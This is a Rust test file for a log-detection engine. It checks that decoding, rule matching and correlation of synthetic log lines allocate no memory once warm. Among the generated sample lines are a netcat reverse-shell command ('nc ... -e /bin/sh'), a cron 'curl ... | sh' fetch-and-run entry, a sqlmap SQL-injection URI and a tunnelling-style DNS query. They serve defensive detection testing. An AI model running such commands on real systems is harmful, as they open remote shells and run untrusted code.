// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.
// SPDX-License-Identifier: MIT

//! Once warm, naming an event's fields, matching it against every rule and
//! counting it in every correlation allocate nothing. Counted with a global
//! allocator, which is the only unsafe code in this crate and exists only
//! in this test.

#![allow(unsafe_code, missing_docs, clippy::unwrap_used)]

use std::alloc::{GlobalAlloc, Layout, System};
use std::cell::Cell;

use wardeon_core::{Event, Limits, ecs};
use wardeon_detect::correlate::EventRef;
use wardeon_detect::decode::{Spare, decode};
use wardeon_detect::engine::Scratch;
use wardeon_detect::ruleset::Ruleset;

struct Counting;

thread_local! {
    static ALLOCS: Cell<u64> = const { Cell::new(0) };
    static ON: Cell<bool> = const { Cell::new(false) };
    /// Bytes that were asked for and will be written to.
    static FILLED: Cell<usize> = const { Cell::new(0) };
}

fn count(bytes: usize) {
    if ON.get() {
        ALLOCS.set(ALLOCS.get() + 1);
        FILLED.set(FILLED.get() + bytes);
    }
}

unsafe impl GlobalAlloc for Counting {
    unsafe fn alloc(&self, l: Layout) -> *mut u8 {
        count(l.size());
        unsafe { System.alloc(l) }
    }
    unsafe fn alloc_zeroed(&self, l: Layout) -> *mut u8 {
        // The system has zeros without anybody writing them.
        count(0);
        unsafe { System.alloc_zeroed(l) }
    }
    unsafe fn dealloc(&self, p: *mut u8, l: Layout) {
        unsafe { System.dealloc(p, l) }
    }
    unsafe fn realloc(&self, p: *mut u8, l: Layout, n: usize) -> *mut u8 {
        count(n);
        unsafe { System.realloc(p, l, n) }
    }
}

#[global_allocator]
static A: Counting = Counting;

/// How many kinds of line there are.
const KINDS: usize = 21;

/// Lines of every kind the decoders and the built-in rules know, attacks
/// among them, with a number that changes from round to round.
fn line(e: &mut Event, kind: usize, i: usize, text: &mut String) {
    use std::fmt::Write;
    text.clear();
    let ip = i % 200;
    let n = i % 60_000;
    let _ = match kind {
        0 => write!(
            text,
            "Dec 29 12:00:01 web-1 sshd[{n}]: Failed password for invalid user u{n} from 10.1.0.{ip} port {n} ssh2"
        ),
        1 => write!(
            text,
            "2026-12-29T12:00:01.5+07:00 web-1 sshd[{n}]: Accepted password for root from 10.1.0.{ip} port {n} ssh2"
        ),
        2 => write!(
            text,
            "10.1.0.{ip} - - [29/Dec/2026:12:00:01 +0700] \"GET /p{n}?id=1%20union%20select%20{n} HTTP/1.1\" 404 {n} \"-\" \"sqlmap/1\""
        ),
        3 => write!(
            text,
            "Dec 29 12:00:01 web-1 sudo: u{n} : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/nc 10.1.0.{ip} {n} -e /bin/sh"
        ),
        4 => write!(
            text,
            "Dec 29 12:00:01 web-1 CRON[{n}]: (root) CMD (curl http://10.1.0.{ip}/{n} | sh)"
        ),
        5 => write!(
            text,
            "Dec 29 12:00:01 web-1 kernel: nginx[{n}]: segfault at {n} ip 0 sp 0 error 4"
        ),
        6 => write!(text, "GET /health 200 in {n}ms from 10.1.0.{ip}"),
        // From here on what devices send over the network.
        7 => write!(
            text,
            "<189>date=2026-12-29 time=12:00:01 devname=\"F\" devid=\"FG\" logid=\"0000000013\" type=\"traffic\" srcip=10.1.0.{ip} srcport={n} dstip=192.0.2.1 dstport={n} proto=6 action=\"deny\" policyid={n} service=\"RDP\""
        ),
        8 => write!(
            text,
            "<164>Dec 29 2026 12:00:01 fw1 : %ASA-4-106023: Deny tcp src outside:10.1.0.{ip}/{n} dst inside:192.0.2.1/{n} by access-group \"OUT\" [0x0, 0x0]"
        ),
        9 => write!(
            text,
            "<27>Dec 29 12:00:01 R1 login failure for user u{n} from 10.1.0.{ip} via ssh"
        ),
        10 => write!(
            text,
            "<134>1 2026-12-29T05:00:01Z OPN filterlog {n} - [meta sequenceId=\"{n}\"] 4,,,10,em0,match,block,in,4,0x0,,64,1,0,DF,6,tcp,60,10.1.0.{ip},192.0.2.1,{n},{n},0,S"
        ),
        11 => write!(
            text,
            "<14>1,2026/12/29 12:00:01,0018,TRAFFIC,drop,1,2026/12/29 12:00:01,10.1.0.{ip},192.0.2.1,,,deny,,,ssh,vsys1,a,b,e1,,l,t,0,1,{n},{n},0,0,0x0,tcp,deny,60,60,0"
        ),
        // Objects, one in the other among them, and one with too much in it.
        13 => write!(
            text,
            r#"{{"ts":1798801199.5,"logger":"http","msg":"","request":{{"client_ip":"10.1.0.{ip}","remote_ip":"10.0.0.9","method":"GET","uri":"/p{n}?a=\u00e9","headers":{{"User-Agent":["sqlmap/{n}"]}}}},"status":404}}"#
        ),
        14 => write!(
            text,
            r#"{{"log":"{{\"level\":\"error\",\"msg\":\"no {n}\",\"src_ip\":\"10.1.0.{ip}\"}}\n","stream":"stdout"}}"#
        ),
        15 => {
            text.push('{');
            for m in 0..70 {
                let _ = write!(text, "\"m{m}\":\"{n}\",");
            }
            write!(text, r#""src_ip":"10.1.0.{ip}"}}"#)
        }
        // What Suricata and Snort see on the network.
        16 => write!(
            text,
            "01/01/2027-10:59:59.069999  [**] [1:{n}:2] ET EXPLOIT x{n} [**] [Classification: Attempted Administrator Privilege Gain] [Priority: 1] {{TCP}} 2001:0db8:0000:0000:0000:0000:0000:{ip:04}:{n} -> 2001:0db8:0000:0000:0000:0000:0000:0001:80"
        ),
        17 => write!(
            text,
            r#"{{"timestamp":"2027-01-01T10:59:59.209999+0000","flow_id":{n},"event_type":"alert","src_ip":"10.1.0.{ip}","src_port":{n},"dest_ip":"192.0.2.53","dest_port":53,"proto":"UDP","alert":{{"action":"allowed","gid":1,"signature_id":{n},"rev":1,"signature":"ET MALWARE x{n}","category":"Domain Observed Used for C2 Detected","severity":1}},"dns":{{"query":[{{"type":"query","id":{n},"rrname":"c{n}.example","rrtype":"A"}}]}}}}"#
        ),
        // And Zeek, of which the first has to be counted by a rule.
        19 => write!(
            text,
            r#"{{"_path":"dns","ts":1798801199.5,"uid":"C{n}","id.orig_h":"10.1.0.{ip}","id.orig_p":{n},"id.resp_h":"192.0.2.53","id.resp_p":53,"proto":"udp","query":"0a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f{n}.t.example","qtype_name":"TXT","answers":["a{n}","b"]}}"#
        ),
        20 => write!(
            text,
            r#"{{"host":"shop.example","_path":"http","ts":1798801199.5,"uid":"C{n}","id.orig_h":"10.1.0.{ip}","id.orig_p":{n},"id.resp_h":"192.0.2.1","id.resp_p":80,"method":"GET","uri":"/p?id={n}","status_code":200}}"#
        ),
        18 => write!(
            text,
            r#"{{"seconds":1798801199,"action":"would_drop","class":"Attempted User Privilege Gain","priority":1,"gid":1,"sid":{n},"rev":6,"rule":"1:{n}:6","msg":"SERVER-OTHER x{n}","proto":"TCP","src_ap":"10.1.0.{ip}:{n}","dst_ap":"192.0.2.1:80"}}"#
        ),
        _ => write!(
            text,
            "<14>Dec 29 12:00:01 UDM CEF:0|Ubiquiti|UniFi Network|9.3.33|544|Login failed|7|act=blocked src=10.1.0.{ip} dst=192.0.2.1 dpt={n} suser=u{n} msg=Login failed for u{n}"
        ),
    };
    let from = match kind {
        6 => "app",
        0..6 | 13..=20 => "file",
        _ => "syslog",
    };
    e.reset(i as i64 * 1_000_000_000, from);
    e.set_message(text);
    e.push_field(ecs::HOST_NAME, "web-1");
}

/// The rules that count may take 18 MiB between them, and on a quiet host use
/// next to nothing of it.
#[test]
fn memory_for_counting_is_taken_as_it_is_used() {
    let set = Ruleset::load(&wardeon_detect::builtin::sources().collect::<Vec<_>>());
    ON.set(true);
    let memory = set.memory();
    ON.set(false);
    let filled = FILLED.get();
    assert!(filled > 0 && filled < 64 << 10, "{filled} bytes written");
    drop(memory);
}

#[test]
fn an_event_is_named_matched_and_counted_without_allocating() {
    let set = Ruleset::load(&wardeon_detect::builtin::sources().collect::<Vec<_>>());
    let (mut memory, mut scratch) = (set.memory(), Scratch::new());
    let mut e = Event::new(0, "", Limits::DEFAULT);
    let mut text = String::with_capacity(1024);
    let mut spare = Spare::default();
    let mut hits = Vec::with_capacity(64);
    let mut matched = 0u64;
    let mut run = |from: usize, to: usize| {
        let mut total = 0;
        for i in from..to {
            line(&mut e, i % KINDS, i, &mut text);
            ON.set(true);
            decode(&mut e, &mut spare);
            hits.clear();
            hits.extend_from_slice(set.matches(&e, &mut scratch));
            for &r in &hits {
                let at = EventRef {
                    time: e.time_unix_nanos(),
                    id: i as u64,
                };
                set.follow(r, &e, at, &mut memory, |_| matched += 1);
            }
            ON.set(false);
            total += ALLOCS.replace(0);
        }
        total
    };
    // The regular expressions build their automata as they meet new text,
    // so a few rounds pass before every kind of line has been seen.
    run(0, 130_000);
    assert_eq!(run(130_000, 260_000), 0);
    assert!(matched > 200_000, "the lines set nothing off: {matched}");
}
